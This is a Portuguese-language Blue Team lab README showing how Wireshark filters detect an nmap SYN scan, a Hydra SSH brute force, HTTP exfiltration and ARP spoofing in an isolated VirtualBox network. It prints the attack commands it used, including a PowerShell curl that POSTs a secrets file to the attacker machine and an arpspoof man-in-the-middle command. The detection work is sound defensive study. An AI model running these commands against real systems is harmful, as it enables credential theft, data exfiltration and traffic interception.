# 🦈 Wireshark — Captura e Análise de Tráfego | Detecção de Anomalias

Lab prático de análise de tráfego de rede com Wireshark, cobrindo captura ao vivo, filtros de display e detecção de 4 cenários reais de ataque em ambiente isolado.

---

## 🖥️ Topologia do Lab

```
┌─────────────────────┐        Host-Only Network         ┌─────────────────────┐
│      Kali Linux      │   192.168.56.0/24 (vboxnet0)    │     Windows 10       │
│   192.168.56.104    │ ◄──────────────────────────────► │   192.168.56.105    │
│     (atacante)       │                                  │      (alvo)          │
└─────────────────────┘                                   └─────────────────────┘
```

| Máquina | SO | IP | Papel |
|---|---|---|---|
| Kali Linux 2025.4 | Debian-based | 192.168.56.104 | Atacante / Analista |
| Windows 10 | Windows | 192.168.56.105 | Alvo |

---

## 🛠️ Ferramentas Utilizadas

| Ferramenta | Versão | Finalidade |
|---|---|---|
| Wireshark | 4.x | Captura e análise de pacotes |
| nmap | 7.x | Port scanning |
| Hydra | 9.6 | Brute force SSH |
| arpspoof (dsniff) | 2.4 | ARP spoofing / MitM |
| Python3 http.server | 3.x | Servidor HTTP para receber exfiltração |

---

## 📋 Filtros de Display Utilizados

| Filtro | Finalidade |
|---|---|
| `icmp` | Isolar tráfego ICMP (ping sweep) |
| `tcp.flags.syn==1 && tcp.flags.ack==0` | Detectar SYN scan / port scan |
| `tcp.flags.syn==1 && tcp.flags.ack==1` | Identificar portas abertas (SYN-ACK) |
| `tcp.flags.reset==1` | Portas que responderam ativamente como fechadas |
| `tcp.port == 22` | Isolar tráfego SSH |
| `ssh` | Visualizar sessões SSHv2 |
| `http.request.method == "POST"` | Detectar uploads / exfiltração HTTP |
| `arp` | Detectar ARP spoofing / gratuitous ARP |

---

## 🔬 Cenários de Detecção

---

### Cenário 1 — Port Scan (nmap SYN Scan)

**Objetivo:** Identificar a assinatura de varredura de portas no tráfego de rede.

**Comando utilizado:**
```bash
sudo nmap -sS 192.168.56.105
sudo nmap -sS -p 3389 192.168.56.105
```

**Filtro aplicado:**
```
tcp.flags.syn==1 && tcp.flags.ack==0
```

**Evidência:**

![Port scan — pacotes SYN gerados pelo nmap](pacotes_SYN_gerados_pelo_scann_do__nmap.png)

![Portas com RST — respondidas ativamente como fechadas](portas_em_que_o_windows_respondeu_ativamente_como_fechadas.png)

**IOCs identificados:**

| Campo | Valor |
|---|---|
| IP origem | 192.168.56.104 (Kali) |
| IP destino | 192.168.56.105 (Windows) |
| Padrão | ~1000 pacotes SYN em sequência rápida para portas distintas |
| Porta aberta detectada | 3389 (RDP) — respondeu SYN-ACK |
| Portas com RST | 7 portas responderam ativamente como fechadas |
| Restante | Silêncio — descartado pelo firewall (filtered) |

**Análise:** O SYN scan envia um SYN para cada porta sem completar o handshake TCP. O padrão de centenas de SYN do mesmo IP de origem em curto intervalo, para portas sequenciais ou aleatórias, é a assinatura primária de varredura. Em um SIEM, uma regra de threshold (ex: >100 SYN/segundo do mesmo IP) dispararia alerta imediato.

---

### Cenário 2 — Brute Force SSH (Hydra)

**Objetivo:** Detectar tentativa de autenticação automatizada por força bruta na porta 22.

**Comando utilizado:**
```bash
hydra -l administrator -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.105 -t 4
```

**Filtros aplicados:**
```
tcp.port == 22
ssh
```

**Evidências:**

![Pacotes de brute force capturados na porta 22](captura_de_pacotes_de_brute_force_no_ssh_windows.png)

![IO Graph — pico constante de tráfego SSH durante o ataque](IO_graphics_do_brute_force.png)

**IOCs identificados:**

| Campo | Valor |
|---|---|
| IP origem | 192.168.56.104 (Kali) |
| IP destino | 192.168.56.105:22 (Windows) |
| Padrão | 1800+ conexões TCP distintas na porta 22 em poucos minutos |
| Volume | 80.000+ pacotes SSH capturados |
| IO Graph | Pico constante de 150–200 pacotes/segundo por 600+ segundos |
| Conteúdo | Encrypted packets — credenciais não visíveis, mas volume entrega o ataque |

**Análise:** O SSHv2 criptografa o conteúdo, tornando as senhas testadas invisíveis. No entanto, o volume e frequência de conexões TCP abertas e encerradas rapidamente na porta 22 são suficientes para detecção. O IO Graph mostra um pico uniforme e sustentado — padrão impossível em uso legítimo. Regra de detecção: >X conexões SSH do mesmo IP em Y segundos.

---

### Cenário 3 — Exfiltração de Dados via HTTP

**Objetivo:** Interceptar transferência de dados sensíveis via protocolo HTTP em texto claro.

**Comandos utilizados:**
```bash
# Kali — servidor receptor
python3 -m http.server 8080
```
```powershell
# Windows — envio do arquivo (simulação de exfiltração)
curl -Method Post -Uri "http://192.168.56.104:8080" -InFile "C:\Users\Public\secrets.txt"
```

**Filtro aplicado:**
```
http.request.method == "POST"
```

**Evidências:**

![Credenciais capturadas via Follow TCP Stream](credenciais_capturadas.png)

**IOCs identificados:**

| Campo | Valor |
|---|---|
| IP origem | 192.168.56.105 (Windows — vítima) |
| IP destino | 192.168.56.104:8080 (Kali — servidor do atacante) |
| Protocolo | HTTP POST em texto claro (sem criptografia) |
| Conteúdo interceptado | `usuario: admin \| senha: P@ssw0rd123 \| servidor: 192.168.56.105` |
| Técnica de análise | Follow → TCP Stream |

**Análise:** Qualquer dado transmitido via HTTP puro é completamente visível na rede para qualquer host em posição de captura. O uso de **Follow TCP Stream** reconstruiu a sessão completa, revelando as credenciais em texto claro. Em ambientes reais, dados sensíveis devem trafegar exclusivamente via HTTPS/TLS. A detecção se dá pelo destino incomum, porta não padrão (8080) e método POST com payload fora do padrão.

---

### Cenário 4 — ARP Spoofing (MitM)

**Objetivo:** Detectar envenenamento de tabela ARP para posicionamento Man-in-the-Middle.

**Comando utilizado:**
```bash
sudo arpspoof -i eth0 -t 192.168.56.105 192.168.56.1
```

**Filtro aplicado:**
```
arp
```

**Evidências:**

![Alta frequência de ARP Replies — padrão do arpspoof](alta_frequencia_de_protocolos_arp_capturados.png)

![Análise do pacote ARP — Sender MAC vs Sender IP](analise_de_pacote_gereado_pelo_arpspoof.png)

**IOCs identificados:**

| Campo | Valor |
|---|---|
| IP origem | 192.168.56.104 (Kali) |
| Alvo | 192.168.56.105 (Windows) |
| Sender MAC | 08:00:27:63:b0:05 (MAC do Kali) |
| Sender IP falsificado | 192.168.56.1 (gateway da rede) |
| Padrão | ARP Replies não solicitados a cada ~2 segundos |
| Consequência | Windows atualiza tabela ARP — todo tráfego ao gateway passa pelo Kali |

**Análise:** O ARP não possui mecanismo de autenticação. O arpspoof envia ARP Replies gratuitos (não solicitados) repetidamente, associando o MAC do Kali ao IP do gateway. Quando o Windows aceita essa associação, passa a enviar todo tráfego destinado ao gateway para o Kali primeiro — posição clássica de MitM. A detecção no Wireshark se dá pela contradição: mesmo MAC respondendo por IPs diferentes, ou mesmo IP sendo anunciado por MACs diferentes em sequência.

---

## 📊 Resumo dos IOCs

| Cenário | Protocolo | Filtro chave | Padrão detectado |
|---|---|---|---|
| Port Scan | TCP | `tcp.flags.syn==1 && tcp.flags.ack==0` | 1000+ SYN para portas distintas em segundos |
| Brute Force SSH | TCP/SSHv2 | `tcp.port == 22` | 1800+ conexões na porta 22 em poucos minutos |
| Exfiltração HTTP | HTTP | `http.request.method == "POST"` | POST para IP externo, credenciais em texto claro |
| ARP Spoofing | ARP | `arp` | Replies não solicitados, MAC falsificando gateway |

---

## 📁 Evidências Coletadas

| Arquivo | Cenário |
|---|---|
| `captura_de_pacotes_icmp_com_o_wireshark.png` | Fase 2 — captura básica ICMP |
| `estatisticas_de_protocolos.png` | Fase 2 — Protocol Hierarchy |
| `pacotes_SYN_gerados_pelo_scann_do__nmap.png` | Cenário 1 — Port Scan |
| `portas_em_que_o_windows_respondeu_ativamente_como_fechadas.png` | Cenário 1 — RST |
| `captura_de_pacotes_de_brute_force_no_ssh_windows.png` | Cenário 2 — Brute Force |
| `IO_graphics_do_brute_force.png` | Cenário 2 — IO Graph |
| `credenciais_capturadas.png` | Cenário 3 — Exfiltração |
| `alta_frequencia_de_protocolos_arp_capturados.png` | Cenário 4 — ARP Spoofing |
| `analise_de_pacote_gereado_pelo_arpspoof.png` | Cenário 4 — ARP packet detail |

---

## 🎯 Aprendizados Principais

- Filtros de display do Wireshark permitem isolar rapidamente o tráfego malicioso em meio a capturas volumosas
- O volume e frequência de conexões entregam ataques automatizados mesmo quando o conteúdo está criptografado (SSH brute force)
- HTTP sem TLS expõe credenciais completamente — Follow TCP Stream reconstrói a sessão inteira
- ARP não possui autenticação nativa — qualquer host na rede pode envenenar tabelas ARP sem obstáculos
- Statistics → IO Graph e Conversations são as ferramentas mais rápidas para identificar anomalias de volume

---

## 🔗 Referências

- [Wireshark Display Filters](https://wiki.wireshark.org/DisplayFilters)
- [Wireshark Filter Reference](https://www.wireshark.org/docs/dfref/)
- [nmap SYN Scan](https://nmap.org/book/synscan.html)
- [THC Hydra](https://github.com/vanhauser-thc/thc-hydra)

---

*Lab desenvolvido como parte do roadmap Blue Team/SOC — portfólio em [github.com/ruancarlosrc](https://github.com/ruancarlosrc)*
